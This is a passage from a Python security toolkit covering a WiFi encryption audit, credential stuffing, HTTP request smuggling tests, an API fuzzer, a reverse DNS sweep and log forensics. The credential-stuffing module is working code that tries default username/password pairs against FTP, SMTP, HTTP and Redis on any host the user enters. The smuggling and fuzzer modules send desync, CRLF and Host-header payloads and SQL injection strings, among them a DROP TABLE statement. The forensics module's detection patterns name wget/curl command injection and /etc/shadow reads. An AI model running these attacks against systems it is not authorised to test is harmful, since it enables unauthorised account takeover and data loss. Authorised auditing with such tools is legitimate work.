
    if vulns:
        out(f"\n  ALL VULNERABILITIES:", C.R + C.BOLD)
        for i, v in enumerate(vulns, 1):
            out(f"  {i:>2}. {v}", C.R, indent=4)

    out(f"{'━'*60}", C.B)
    Report.score("Vuln Scan", score)

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 30: WIFI SECURITY AUDIT (Network)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_wifi_audit():
    """WiFi security audit — encryption type, signal strength, suspicious networks"""
    header("MODULE 30 — WIFI SECURITY AUDIT")

    if sys.platform != 'win32':
        out("[!] WiFi audit requires Windows (netsh)", C.R)
        return

    out("Scanning WiFi networks...\n", C.Y)

    try:
        result = subprocess.run(['netsh', 'wlan', 'show', 'networks', 'mode=bssid'],
                                capture_output=True, text=True, timeout=15)
        networks_raw = result.stdout

        # Parse networks
        networks = []
        current = {}
        for line in networks_raw.split('\n'):
            line = line.strip()
            if line.startswith('SSID') and ':' in line and 'BSSID' not in line:
                if current.get('ssid'):
                    networks.append(current)
                current = {'ssid': line.split(':', 1)[1].strip()}
            elif 'Authentication' in line and ':' in line:
                current['auth'] = line.split(':', 1)[1].strip()
            elif 'Encryption' in line and ':' in line:
                current['encrypt'] = line.split(':', 1)[1].strip()
            elif 'Signal' in line and ':' in line:
                try:
                    current['signal'] = int(line.split(':', 1)[1].strip().replace('%',''))
                except:
                    current['signal'] = 0
            elif 'BSSID' in line and ':' in line:
                current['bssid'] = line.split(':', 1)[1].strip()
            elif 'Channel' in line and ':' in line:
                current['channel'] = line.split(':', 1)[1].strip()
        if current.get('ssid'):
            networks.append(current)

        out(f"  Networks found: {len(networks)}\n", C.CY)
        out(f"  {'SSID':<30} {'Auth':<16} {'Encrypt':<12} {'Signal':<8} {'Risk'}", C.BOLD, indent=4)
        out(f"  {'─'*80}", C.B, indent=4)

        vulns = []
        for net in networks:
            ssid = net.get('ssid', 'Hidden')
            auth = net.get('auth', '?')
            encrypt = net.get('encrypt', '?')
            signal = net.get('signal', 0)
            bssid = net.get('bssid', '?')

            # Risk assessment
            risk = ""
            color = C.G
            if auth in ('Open', 'Open System') or encrypt in ('None', 'Clear'):
                risk = "OPEN — NO ENCRYPTION!"
                color = C.R + C.BOLD
                vulns.append(f"{ssid}: Open network (no encryption)")
                Report.add("WiFi", f"open_{ssid}", bssid, "critical")
            elif 'WEP' in auth or 'WEP' in encrypt:
                risk = "WEP — crackable in minutes!"
                color = C.R
                vulns.append(f"{ssid}: WEP encryption (crackable)")
                Report.add("WiFi", f"wep_{ssid}", bssid, "critical")
            elif 'WPA' in auth and 'WPA2' not in auth and 'WPA3' not in auth:
                risk = "WPA — weak"
                color = C.Y
                vulns.append(f"{ssid}: WPA (use WPA2/WPA3)")
                Report.add("WiFi", f"wpa_{ssid}", bssid, "medium")
            elif 'WPA2' in auth:
                risk = "OK (WPA2)"
                color = C.G
            elif 'WPA3' in auth:
                risk = "STRONG (WPA3)"
                color = C.G + C.BOLD

            sig_bar = '█' * (signal // 10) + '░' * (10 - signal // 10)
            out(f"  {ssid[:28]:<30} {auth:<16} {encrypt:<12} [{sig_bar}] {risk}", color, indent=4)

        # Current connection
        out(f"\n  Current Connection:", C.CY + C.BOLD)
        try:
            curr = subprocess.run(['netsh', 'wlan', 'show', 'interfaces'],
                                  capture_output=True, text=True, timeout=5)
            for line in curr.stdout.split('\n'):
                line = line.strip()
                if any(k in line for k in ['SSID','Authentication','Cipher','Signal','Channel','Radio type']):
                    out(f"  {line}", C.W, indent=4)
        except:
            pass

        # Summary
        out(f"\n  WIFI SECURITY SUMMARY:", C.CY + C.BOLD)
        if vulns:
            out(f"  [!] {len(vulns)} security issues found!", C.R + C.BOLD, indent=4)
            for v in vulns:
                out(f"    → {v}", C.R, indent=6)
            Report.score("WiFi Audit", max(0, 100 - len(vulns) * 20))
        else:
            out(f"  [+] All networks use adequate encryption", C.G + C.BOLD, indent=4)
            Report.score("WiFi Audit", 90)

        out(f"\n  Recommendations:", C.CY)
        out(f"  1. Use WPA3 if supported, minimum WPA2-AES", C.W, indent=4)
        out(f"  2. Disable WPS (WiFi Protected Setup)", C.W, indent=4)
        out(f"  3. Change default router admin credentials", C.W, indent=4)
        out(f"  4. Enable MAC filtering for known devices", C.W, indent=4)
        out(f"  5. Use separate guest network for visitors", C.W, indent=4)

    except Exception as e:
        out(f"  [!] WiFi scan error: {e}", C.R)

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 31: CREDENTIAL STUFFING (Attack)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_credential_stuff():
    """Test common credential pairs against multiple services"""
    header("MODULE 31 — CREDENTIAL STUFFING")
    out("[!] Test against YOUR OWN services only!", C.R + C.BOLD)
    out("[!] Educational demonstration of credential stuffing attacks\n", C.Y)

    target = input("  Target host: ").strip()
    if not target:
        return

    out("\n  Available services:", C.CY)
    out("  [1] FTP (21)    [2] SMTP (587)   [3] HTTP Basic Auth", C.W, indent=4)
    out("  [4] MySQL (3306) [5] SSH (22)     [6] Redis (6379)", C.W, indent=4)

    svc_choice = input("\n  Service: ").strip()
    max_attempts = min(int(input("  Max attempts (5-100): ").strip() or "20"), 100)

    # Common credential pairs
    cred_pairs = [
        ('admin', 'admin'), ('admin', 'password'), ('admin', 'admin123'),
        ('root', 'root'), ('root', 'toor'), ('root', 'password'),
        ('user', 'user'), ('user', 'password'), ('test', 'test'),
        ('guest', 'guest'), ('oracle', 'oracle'), ('postgres', 'postgres'),
        ('mysql', 'mysql'), ('ftp', 'ftp'), ('anonymous', 'anonymous'),
        ('admin', '123456'), ('admin', 'letmein'), ('admin', 'welcome'),
        ('administrator', 'password'), ('manager', 'manager'),
        ('sa', ''), ('sa', 'sa'), ('dba', 'dba'), ('sysadmin', 'sysadmin'),
        ('backup', 'backup'), ('webmaster', 'webmaster'),
        ('info', 'info'), ('support', 'support'), ('demo', 'demo'),
        ('operator', 'operator'), ('service', 'service'),
    ][:max_attempts]

    out(f"\n  Target  : {target}", C.CY)
    out(f"  Service : {['FTP','SMTP','HTTP','MySQL','SSH','Redis'][int(svc_choice)-1] if svc_choice in '123456' else 'Unknown'}", C.CY)
    out(f"  Testing : {len(cred_pairs)} credential pairs\n", C.Y)

    found = []
    tested = 0
    t0 = time.time()

    for user, pwd in cred_pairs:
        tested += 1
        pct = progress_bar(tested, len(cred_pairs))
        print(f"\r  {C.CY}{pct}{C.RESET} Trying: {user}:{pwd}    ", end="", flush=True)

        try:
            if svc_choice == '1':  # FTP
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(4)
                s.connect((target, 21))
                s.recv(256)
                s.send(f"USER {user}\r\n".encode())
                s.recv(256)
                s.send(f"PASS {pwd}\r\n".encode())
                resp = s.recv(256).decode(errors='ignore')
                s.close()
                if '230' in resp:
                    print(f"\r  {C.R+C.BOLD}[!!!] SUCCESS: {user}:{pwd} (FTP){C.RESET}              ")
                    found.append(('FTP', user, pwd))
                    Report.add("Cred Stuff", f"ftp_{user}", "SUCCESS", "critical")

            elif svc_choice == '5':  # SSH
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(4)
                if s.connect_ex((target, 22)) == 0:
                    banner = s.recv(256).decode(errors='ignore')
                    # SSH requires key exchange — just check if port is open
                    out(f"\n  [i] SSH open: {banner.strip()[:50]}", C.Y, indent=4)
                    out(f"  [i] Full SSH test requires paramiko library", C.DIM, indent=4)
                s.close()

            elif svc_choice == '6':  # Redis
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(4)
                s.connect((target, 6379))
                if pwd:
                    s.send(f"AUTH {pwd}\r\n".encode())
                    resp = s.recv(256).decode(errors='ignore')
                    if '+OK' in resp:
                        print(f"\r  {C.R+C.BOLD}[!!!] SUCCESS: Redis auth with '{pwd}'{C.RESET}         ")
                        found.append(('Redis', '', pwd))
                        Report.add("Cred Stuff", "redis_auth", pwd, "critical")
                else:
                    s.send(b"PING\r\n")
                    resp = s.recv(256).decode(errors='ignore')
                    if '+PONG' in resp:
                        print(f"\r  {C.R+C.BOLD}[!!!] Redis accessible WITHOUT auth!{C.RESET}          ")
                        found.append(('Redis', 'no-auth', ''))
                        Report.add("Cred Stuff", "redis_noauth", "no password", "critical")
                s.close()

            elif svc_choice == '3':  # HTTP Basic Auth
                creds = base64.b64encode(f"{user}:{pwd}".encode()).decode()
                resp = requests.get(f"http://{target}", timeout=4,
                                    headers={'Authorization': f'Basic {creds}'})
                if resp.status_code == 200:
                    print(f"\r  {C.R+C.BOLD}[!!!] SUCCESS: {user}:{pwd} (HTTP){C.RESET}           ")
                    found.append(('HTTP', user, pwd))
                    Report.add("Cred Stuff", f"http_{user}", "SUCCESS", "critical")

            elif svc_choice == '2':  # SMTP
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(4)
                s.connect((target, 587))
                s.recv(256)
                s.send(b"EHLO test\r\n")
                s.recv(1024)
                s.send(b"AUTH LOGIN\r\n")
                s.recv(256)
                s.send(base64.b64encode(user.encode()) + b"\r\n")
                s.recv(256)
                s.send(base64.b64encode(pwd.encode()) + b"\r\n")
                resp = s.recv(256).decode(errors='ignore')
                s.close()
                if '235' in resp:
                    print(f"\r  {C.R+C.BOLD}[!!!] SUCCESS: {user}:{pwd} (SMTP){C.RESET}           ")
                    found.append(('SMTP', user, pwd))
                    Report.add("Cred Stuff", f"smtp_{user}", "SUCCESS", "critical")

            elif svc_choice == '4':  # MySQL
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(4)
                if s.connect_ex((target, 3306)) == 0:
                    banner = s.recv(256)
                    out(f"\n  [i] MySQL open — protocol requires client library", C.Y, indent=4)
                    out(f"  [i] Banner: {banner[:40]}", C.DIM, indent=4)
                s.close()

            time.sleep(0.3)  # Rate limit
        except Exception:
            pass

    elapsed = time.time() - t0
    print()

    # Results
    out(f"\n  CREDENTIAL STUFFING RESULTS:", C.CY + C.BOLD)
    out(f"  Tested  : {tested} pairs in {elapsed:.1f}s", C.W, indent=4)
    out(f"  Found   : {len(found)} valid credentials", C.R if found else C.G, indent=4)

    if found:
        out(f"\n  COMPROMISED CREDENTIALS:", C.R + C.BOLD)
        for svc, user, pwd in found:
            out(f"  [{svc}] {user} : {pwd or '(empty)'}", C.R, indent=4)
        out(f"\n  [!] IMMEDIATELY change these passwords!", C.R + C.BOLD)
        out(f"  [!] Enable multi-factor authentication!", C.R + C.BOLD)
        Report.score("Credential Stuff", max(0, 100 - len(found) * 30))
    else:
        out(f"\n  [+] No valid credentials found", C.G + C.BOLD, indent=4)
        Report.score("Credential Stuff", 90)

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 32: HTTP REQUEST SMUGGLING (Attack)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_http_smuggling():
    """Test for HTTP request smuggling vulnerabilities (CL.TE, TE.CL)"""
    header("MODULE 32 — HTTP REQUEST SMUGGLING")
    url = input("  Target URL: ").strip()
    if not url.startswith("http"): url = "https://" + url
    domain = urlparse(url).netloc

    out(f"Testing {domain} for HTTP request smuggling...\n", C.Y)
    vulns = []

    # Test 1: CL.TE smuggling detection
    out(f"  [1] CL.TE Smuggling Detection:", C.CY + C.BOLD)
    try:
        # Send request with mismatched Content-Length and Transfer-Encoding
        body = "0\r\n\r\nGET /admin HTTP/1.1\r\nHost: " + domain + "\r\n\r\n"
        headers = {
            'Content-Length': '4',
            'Transfer-Encoding': 'chunked',
        }
        resp = requests.post(url, data=body, headers=headers, timeout=8, allow_redirects=False)
        # If response time is significantly different, may indicate smuggling
        if resp.status_code in (400, 403, 502, 503):
            out(f"  [!] Server responded {resp.status_code} to malformed request", C.Y, indent=4)
            out(f"      Response time: {resp.elapsed.total_seconds():.3f}s", C.W, indent=4)
        else:
            out(f"  [+] Normal response ({resp.status_code}) — likely safe", C.G, indent=4)
    except Exception as e:
        out(f"  [i] Request failed: {e}", C.DIM, indent=4)

    # Test 2: TE.CL smuggling detection
    out(f"\n  [2] TE.CL Smuggling Detection:", C.CY + C.BOLD)
    try:
        body = "0\r\n\r\nX"
        headers = {
            'Content-Length': '6',
            'Transfer-Encoding': 'chunked',
        }
        t0 = time.time()
        resp1 = requests.post(url, data=body, headers=headers, timeout=8, allow_redirects=False)
        t1 = time.time()

        # Send second request to see if first was "smuggled"
        t2 = time.time()
        resp2 = requests.get(url, timeout=8, allow_redirects=False)
        t3 = time.time()

        delay1 = t1 - t0
        delay2 = t3 - t2

        out(f"  Request 1: {resp1.status_code} ({delay1:.3f}s)", C.W, indent=4)
        out(f"  Request 2: {resp2.status_code} ({delay2:.3f}s)", C.W, indent=4)

        if delay1 > 5:
            out(f"  [!] First request delayed — possible desync!", C.R, indent=4)
            vulns.append("TE.CL desync detected (delay)")
            Report.add("HTTP Smuggling", "tecl_delay", f"{delay1:.1f}s", "high")
        else:
            out(f"  [+] No timing anomaly detected", C.G, indent=4)
    except Exception as e:
        out(f"  [i] Test failed: {e}", C.DIM, indent=4)

    # Test 3: CRLF injection in headers
    out(f"\n  [3] CRLF Header Injection:", C.CY + C.BOLD)
    crlf_payloads = [
        ('/path%0d%0aInjected: true', 'URL-encoded CRLF'),
        ('/path%0aInjected: true', 'URL-encoded LF only'),
        ('/path%E5%98%8A%E5%98%8DInjected: true', 'Unicode CRLF (WAF bypass)'),
    ]
    for payload, desc in crlf_payloads:
        try:
            test_url = f"{url}{payload}"
            resp = requests.get(test_url, timeout=5, allow_redirects=False)
            if 'Injected' in str(resp.headers):
                out(f"  [!] {desc}: INJECTED!", C.R + C.BOLD, indent=4)
                vulns.append(f"CRLF: {desc}")
                Report.add("HTTP Smuggling", f"crlf_{desc}", "injected", "high")
            else:
                out(f"  [+] {desc}: clean ({resp.status_code})", C.G, indent=4)
        except:
            pass

    # Test 4: Host header attacks
    out(f"\n  [4] Host Header Attacks:", C.CY + C.BOLD)
    host_payloads = [
        ('localhost', 'localhost bypass'),
        ('127.0.0.1', 'loopback bypass'),
        (f'{domain}.evil.com', 'subdomain confusion'),
        ('', 'empty host'),
    ]
    for host_val, desc in host_payloads:
        try:
            resp = requests.get(url, timeout=5, headers={'Host': host_val}, allow_redirects=False)
            if resp.status_code == 200 and host_val not in ('', ):
                out(f"  [!] {desc}: got 200 OK!", C.Y, indent=4)
                if 'evil.com' in resp.text[:2000].lower():
                    out(f"      [!!!] Host reflected in body!", C.R + C.BOLD, indent=6)
                    vulns.append(f"Host header: {desc} reflected")
                    Report.add("HTTP Smuggling", f"host_{desc}", "reflected", "high")
            else:
                out(f"  [+] {desc}: {resp.status_code}", C.G, indent=4)
        except:
            pass

    # Test 5: HTTP/0.9 request
    out(f"\n  [5] HTTP/0.9 Downgrade:", C.CY + C.BOLD)
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(5)
        port = 443 if 'https' in url else 80
        s.connect((domain, port))
        if port == 443:
            ctx = ssl.create_default_context()
            s = ctx.wrap_socket(s, server_hostname=domain)
        s.send(f"GET / HTTP/0.9\r\n\r\n".encode())
        resp = s.recv(1024).decode(errors='ignore')
        s.close()
        if resp and not resp.startswith('HTTP/'):
            out(f"  [!] Server accepted HTTP/0.9 — potential downgrade!", C.Y, indent=4)
            vulns.append("HTTP/0.9 accepted")
        else:
            out(f"  [+] HTTP/0.9 rejected", C.G, indent=4)
    except Exception as e:
        out(f"  [i] Test failed: {e}", C.DIM, indent=4)

    # Summary
    out(f"\n  SMUGGLING TEST SUMMARY:", C.CY + C.BOLD)
    if vulns:
        out(f"  [!] {len(vulns)} potential vulnerabilities:", C.R + C.BOLD, indent=4)
        for v in vulns:
            out(f"    → {v}", C.R, indent=6)
    else:
        out(f"  [+] No smuggling vulnerabilities detected", C.G + C.BOLD, indent=4)
    Report.score("HTTP Smuggling", max(0, 100 - len(vulns) * 20))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 33: API FUZZER (Attack)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_api_fuzzer():
    """Fuzz REST API endpoints for vulnerabilities (SQLi, IDOR, info leak)"""
    header("MODULE 33 — API FUZZER")
    base_url = input("  Base API URL (e.g. https://api.example.com): ").strip()
    if not base_url.startswith("http"): base_url = "https://" + base_url
    base_url = base_url.rstrip("/")

    out(f"Fuzzing {base_url}...\n", C.Y)

    # Common API endpoints
    api_endpoints = [
        '/api/v1/users', '/api/v1/admin', '/api/v2/users', '/api/v1/config',
        '/api/v1/debug', '/api/v1/health', '/api/v1/status', '/api/v1/info',
        '/api/users', '/api/admin', '/api/config', '/api/debug',
        '/api/docs', '/api/swagger', '/api/graphql', '/api/schema',
        '/graphql', '/graphiql', '/api/v1/tokens', '/api/v1/keys',
        '/api/v1/internal', '/api/v1/private', '/api/v1/export',
        '/api/v1/backup', '/api/v1/logs', '/api/v1/metrics',
        '/.well-known/security.txt', '/robots.txt', '/sitemap.xml',
        '/api/v1/users/1', '/api/v1/users/0', '/api/v1/users/admin',
    ]

    # SQLi payloads
    sqli_payloads = [
        "' OR 1=1--",
        "' UNION SELECT NULL--",
        "1' AND 1=1--",
        "admin'--",
        "1; DROP TABLE users--",
    ]

    vulns = []
    found_endpoints = []
    t0 = time.time()

    # Phase 1: Endpoint discovery
    out(f"  Phase 1: Endpoint Discovery ({len(api_endpoints)} paths)", C.CY + C.BOLD)

    def _check_ep(ep):
        try:
            resp = requests.get(f"{base_url}{ep}", timeout=4,
                                headers={'User-Agent':'APIFuzzer/1.0', 'Accept':'application/json'})
            return (ep, resp.status_code, len(resp.content), resp.headers.get('Content-Type',''))
        except:
            return (ep, 0, 0, '')

    with ThreadPoolExecutor(max_workers=20) as pool:
        futs = [pool.submit(_check_ep, ep) for ep in api_endpoints]
        for f in as_completed(futs):
            ep, code, size, ctype = f.result()
            if code in (200, 401, 403, 405):
                found_endpoints.append((ep, code, size, ctype))
                label = {200:"OPEN",401:"AUTH",403:"DENIED",405:"NO_METHOD"}[code]
                color = C.G if code==200 else C.Y
                out(f"  [{code}] {ep:<40} {label:<10} ({size}B)", color, indent=4)
                if code == 200 and ep not in ('/robots.txt', '/sitemap.xml'):
                    Report.add("API Fuzz", f"endpoint_{ep}", f"{code} OPEN ({size}B)",
                               "high" if 'admin' in ep or 'debug' in ep else "medium")

    # Phase 2: SQLi testing on found endpoints
    out(f"\n  Phase 2: SQLi Testing ({len(sqli_payloads)} payloads × {len(found_endpoints)} endpoints)", C.CY + C.BOLD)
    for ep, code, _, ctype in found_endpoints:
        if code != 200:
            continue
        for payload in sqli_payloads:
            try:
                # Test as query parameter
                test_url = f"{base_url}{ep}?id={payload}"
                resp = requests.get(test_url, timeout=4,
                                    headers={'User-Agent':'APIFuzzer/1.0'})
                body = resp.text.lower()

                # Check for SQL error signatures
                sql_errors = ['sql syntax', 'mysql', 'ora-', 'postgresql', 'sqlite',
                              'unclosed quotation', 'quoted string', 'sql error',
                              'warning: mysql', 'pg_query', 'sqlite3']
                if any(err in body for err in sql_errors):
                    out(f"  [!!!] SQLi on {ep}?id=  →  SQL error in response!", C.R + C.BOLD, indent=4)
                    vulns.append(f"SQLi: {ep}?id={payload[:20]}")
                    Report.add("API Fuzz", f"sqli_{ep}", payload, "critical")
                    break

                # Check for unexpected data exposure
                if resp.status_code == 200 and len(resp.content) > 5000:
                    if any(kw in body for kw in ['password', 'secret', 'token', 'api_key']):
                        out(f"  [!] Data leak on {ep} — sensitive keywords found!", C.R, indent=4)
                        vulns.append(f"Data leak: {ep}")
                        Report.add("API Fuzz", f"leak_{ep}", "sensitive data exposed", "high")

            except:
                pass

    # Phase 3: IDOR testing
    out(f"\n  Phase 3: IDOR (Insecure Direct Object Reference)", C.CY + C.BOLD)
    idor_endpoints = [ep for ep, code, _, _ in found_endpoints if code == 200 and '/users/' in ep]
    for ep in idor_endpoints:
        for uid in [1, 2, 100, 999, 0, -1]:
            try:
                test_ep = ep.rsplit('/', 1)[0] + f'/{uid}'
                resp = requests.get(f"{base_url}{test_ep}", timeout=4,
                                    headers={'User-Agent':'APIFuzzer/1.0'})
                if resp.status_code == 200 and len(resp.content) > 10:
                    out(f"  [!] IDOR: {test_ep} → accessible as user {uid}!", C.Y, indent=4)
                    vulns.append(f"IDOR: {test_ep}")
                    Report.add("API Fuzz", f"idor_{test_ep}", f"user {uid}", "high")
                    break
            except:
                pass

    elapsed = time.time() - t0

    # Summary
    out(f"\n  API FUZZING RESULTS ({elapsed:.1f}s):", C.CY + C.BOLD)
    out(f"  Endpoints found  : {len(found_endpoints)}", C.W, indent=4)
    out(f"  Vulnerabilities  : {len(vulns)}", C.R if vulns else C.G, indent=4)
    if vulns:
        out(f"\n  ALL VULNS:", C.R + C.BOLD)
        for v in vulns:
            out(f"    → {v}", C.R, indent=6)
    Report.score("API Fuzz", max(0, 100 - len(vulns) * 15))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 34: REVERSE DNS SWEEP (Recon)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_reverse_dns():
    """Scan IP range and resolve hostnames — find hidden servers"""
    header("MODULE 34 — REVERSE DNS SWEEP")
    network = input("  Network (e.g. 192.168.1): ").strip()
    if not network:
        return

    start = int(input("  Start IP (default=1): ").strip() or "1")
    end = min(int(input("  End IP (default=254): ").strip() or "254"), 254)

    out(f"\n  Sweeping {network}.{start}-{end} ({end-start+1} hosts)...\n", C.Y)
    found = []
    t0 = time.time()

    def _rdns(ip_last):
        ip = f"{network}.{ip_last}"
        try:
            hostname = socket.gethostbyaddr(ip)[0]
            return (ip, hostname)
        except:
            # Try direct connection to check if host is alive
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(1)
                if s.connect_ex((ip, 80)) == 0 or s.connect_ex((ip, 443)) == 0:
                    s.close()
                    return (ip, "[alive, no rDNS]")
                s.close()
            except:
                pass
            return None

    with ThreadPoolExecutor(max_workers=50) as pool:
        futs = [pool.submit(_rdns, i) for i in range(start, end + 1)]
        for f in as_completed(futs):
            r = f.result()
            if r:
                ip, hostname = r
                found.append(r)
                is_rdns = hostname != "[alive, no rDNS]"
                color = C.G if is_rdns else C.Y
                out(f"  [+] {ip:<20} {hostname}", color, indent=4)
                Report.add("Reverse DNS", ip, hostname, "medium" if is_rdns else "info")

    elapsed = time.time() - t0
    rdns_count = len([f for f in found if f[1] != "[alive, no rDNS]"])
    alive_count = len(found) - rdns_count

    out(f"\n  SWEEP RESULTS ({elapsed:.1f}s):", C.CY + C.BOLD)
    out(f"  Hosts with rDNS : {rdns_count}", C.W, indent=4)
    out(f"  Alive (no rDNS) : {alive_count}", C.W, indent=4)
    out(f"  Total found     : {len(found)}", C.W, indent=4)

    # Identify interesting hostnames
    interesting_kw = ['mail','smtp','mx','dns','ns','vpn','gateway','router','firewall',
                      'dc','domain','ad','ldap','sql','db','backup','nas','fileserver']
    for ip, hostname in found:
        if any(kw in hostname.lower() for kw in interesting_kw):
            out(f"  [!] Interesting: {ip} → {hostname}", C.R + C.BOLD, indent=4)
            Report.add("Reverse DNS", f"interesting_{ip}", hostname, "high")

    Report.score("Reverse DNS", min(len(found) * 5, 100))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 35: LOG FORENSICS (Forensics)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_log_forensics():
    """Analyze log files for attack patterns, anomalies, and indicators of compromise"""
    header("MODULE 35 — LOG FORENSICS")
    out("[1] Apache/Nginx Access Log", C.W)
    out("[2] Custom Log File", C.W)
    out("[3] Windows Event Log Summary", C.W)

    choice = input("\n  Choice: ").strip()

    if choice == '3':  # Windows Event Log
        out(f"\n  Querying Windows Event Logs...\n", C.Y)
        try:
            # Failed logins
            result = subprocess.run(
                ['wevtutil', 'qe', 'Security', '/c:20', '/f:text',
                 '/q:*[System[EventID=4625]]'],
                capture_output=True, text=True, timeout=15)
            failed_logins = result.stdout.strip()
            if failed_logins:
                out(f"  Failed Login Events (EventID 4625):", C.R + C.BOLD)
                # Count events
                events = failed_logins.count('Event[')
                out(f"  Count: {events}", C.R, indent=4)
                if events > 10:
                    out(f"  [!] Brute-force attack detected ({events} failed logins)!", C.R + C.BOLD, indent=4)
                    Report.add("Log Forensics", "brute_force", f"{events} failed logins", "critical")
                Report.add("Log Forensics", "failed_logins", str(events), "high" if events > 5 else "info")
            else:
                out(f"  [+] No failed login events found", C.G)

            # Privilege escalation
            result2 = subprocess.run(
                ['wevtutil', 'qe', 'Security', '/c:10', '/f:text',
                 '/q:*[System[EventID=4672]]'],
                capture_output=True, text=True, timeout=10)
            if result2.stdout.strip():
                priv_events = result2.stdout.count('Event[')
                out(f"  Privilege Assignment Events: {priv_events}", C.Y, indent=4)
                Report.add("Log Forensics", "priv_events", str(priv_events), "medium")

            # Service installation
            result3 = subprocess.run(
                ['wevtutil', 'qe', 'System', '/c:10', '/f:text',
                 '/q:*[System[EventID=7045]]'],
                capture_output=True, text=True, timeout=10)
            if result3.stdout.strip():
                svc_events = result3.stdout.count('Event[')
                out(f"  New Service Installations: {svc_events}", C.Y, indent=4)
                if svc_events > 3:
                    out(f"  [!] Multiple service installations — possible persistence!", C.R, indent=4)
                    Report.add("Log Forensics", "service_installs", str(svc_events), "high")

        except Exception as e:
            out(f"  [!] Error: {e}", C.R)
        Report.score("Log Forensics", 70)
        return

    # File-based log analysis
    path = input("  Log file path: ").strip().strip('"')
    if not os.path.isfile(path):
        out("  [!] File not found!", C.R)
        return

    with open(path, 'r', encoding='utf-8', errors='ignore') as f:
        lines = f.readlines()

    out(f"\n  Analyzing {len(lines)} log lines from {os.path.basename(path)}...\n", C.CY)

    # Attack patterns
    patterns = {
        'SQL Injection': [r"('|%27).*(--|%23|union|select|drop|insert|update|delete)",
                          r"(union\s+select|or\s+1=1|and\s+1=1)", r"(;\s*drop\s+table)"],
        'XSS': [r"(<script|%3Cscript|javascript:|on\w+=)", r"(alert\(|prompt\(|confirm\()"],
        'Path Traversal': [r"(\.\.[\/\\]|%2e%2e|\.\.%2f)", r"(/etc/passwd|/etc/shadow|boot\.ini)"],
        'Command Injection': [r"(;\s*(ls|cat|id|whoami|uname|wget|curl))", r"(\|\s*(bash|sh|cmd))"],
        'LDAP Injection': [r"(\*\)\(|\)\(&|\)\(\|)"],
        'XXE': [r"(<!ENTITY|<!DOCTYPE.*\[)"],
        'SSRF': [r"(127\.0\.0\.1|localhost|169\.254\.|0\.0\.0\.0)"],
    }

    findings = {}
    ip_counter = {}
    status_counter = {}
    suspicious_ips = set()

    for line in lines:
        # Extract IP
        ip_match = re.search(r'(\d+\.\d+\.\d+\.\d+)', line)
        if ip_match:
            ip = ip_match.group(1)
            ip_counter[ip] = ip_counter.get(ip, 0) + 1

        # Extract status code
        status_match = re.search(r'\s([2-5]\d{2})\s', line)
        if status_match:
            code = status_match.group(1)
            status_counter[code] = status_counter.get(code, 0) + 1

        # Check attack patterns
        line_lower = line.lower()
        for attack_name, regex_list in patterns.items():
            for regex in regex_list:
                if re.search(regex, line_lower, re.I):
                    if attack_name not in findings:
                        findings[attack_name] = []
                    findings[attack_name].append(line.strip()[:100])
                    if ip_match:
                        suspicious_ips.add(ip_match.group(1))
                    break

    # Display results
    out(f"  ATTACK PATTERN DETECTION:", C.CY + C.BOLD)
    total_attacks = 0
    for attack, examples in findings.items():
        count = len(examples)
        total_attacks += count
        color = C.R if count > 5 else C.Y
        out(f"  {attack:<22} {count:>5} hits", color, indent=4)
        Report.add("Log Forensics", attack, f"{count} occurrences", "critical" if count > 10 else "high")
        for ex in examples[:3]:
            out(f"    → {ex[:70]}", C.DIM, indent=6)

    # Top attackers
    out(f"\n  TOP ATTACKERS:", C.CY + C.BOLD)
    sorted_ips = sorted(ip_counter.items(), key=lambda x: x[1], reverse=True)[:10]
    for ip, count in sorted_ips:
        is_attacker = ip in suspicious_ips
        marker = " [ATTACKER]" if is_attacker else ""
        color = C.R + C.BOLD if is_attacker else C.W
        out(f"  {ip:<20} {count:>5} requests{marker}", color, indent=4)
        if is_attacker:
            Report.add("Log Forensics", f"attacker_{ip}", f"{count} requests", "high")

    # Status code analysis
    out(f"\n  STATUS CODES:", C.CY + C.BOLD)
    for code, count in sorted(status_counter.items(), key=lambda x: x[1], reverse=True):
        color = C.R if code.startswith('5') else C.Y if code.startswith('4') else C.G
        out(f"  {code}: {count}", color, indent=4)

    # Anomaly detection
    out(f"\n  ANOMALY DETECTION:", C.CY + C.BOLD)
    error_4xx = sum(v for k, v in status_counter.items() if k.startswith('4'))
    error_5xx = sum(v for k, v in status_counter.items() if k.startswith('5'))
    total_req = sum(status_counter.values()) or 1

    if error_4xx / total_req > 0.3:
        out(f"  [!] High 4xx error rate ({error_4xx}/{total_req}) — scanning/enumeration!", C.R, indent=4)
    if error_5xx > 10:
